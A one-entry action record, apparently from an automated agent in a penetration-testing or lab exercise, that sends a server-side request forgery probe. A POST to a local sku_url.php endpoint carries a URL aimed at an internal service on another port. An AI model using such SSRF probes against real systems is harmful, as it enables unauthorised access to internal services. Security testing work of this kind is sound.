# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, test if /sku_process accepts sku parameter via GET query string through SSRF","directly_call_identifier":"ssrf_probe_sku_process_with_sku_param","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"url=http://127.0.0.1:4455/sku_process?sku=TRF123","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"}}
```

